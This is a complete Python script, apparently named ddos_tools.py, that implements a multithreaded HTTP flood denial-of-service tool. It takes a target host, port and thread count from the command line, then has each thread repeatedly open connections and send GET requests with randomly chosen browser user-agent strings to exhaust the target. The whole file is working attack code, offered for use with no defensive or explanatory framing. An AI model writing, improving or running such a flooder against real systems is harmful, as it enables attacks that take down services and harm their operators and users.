import socket
import threading
import time
import random
import sys

class DDOS:
    def __init__(self, target, port, threads):
        self.target = target
        self.port = port
        self.threads = threads
        self.running = True
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (X11; Linux i686; rv:89.0) Gecko/20100101 Firefox/89.0",
        ]

    def attack(self):
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.connect((self.target, self.port))

                user_agent = random.choice(self.user_agents)
                http_header = f"GET / HTTP/1.1\r\nHost: {self.target}\r\nUser-Agent: {user_agent}\r\nConnection: keep-alive\r\n\r\n"
                sock.send(http_header.encode())

                print(f"Attacking {self.target}:{self.port}")
                sock.close()

            except socket.error as e:
                print(f"Socket error: {e}")
                time.sleep(1)

            except Exception as e:
                print(f"Error: {e}")
                time.sleep(1)

    def stop(self):
        self.running = False

def main():
    if len(sys.argv) != 4:
        print("Usage: python ddos_tools.py <target> <port> <threads>")
        return

    target = sys.argv[1]
    port = int(sys.argv[2])
    threads = int(sys.argv[3])

    ddos = DDOS(target, port, threads)
    print(f"Starting DDOS attack on {target}:{port} with {threads} threads.")

    attack_threads = []
    for _ in range(threads):
        thread = threading.Thread(target=ddos.attack)
        attack_threads.append(thread)
        thread.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("Stopping attack...")
        ddos.stop()
        for thread in attack_threads:
            thread.join()
        print("Attack stopped.")

if __name__ == "__main__":
    main()
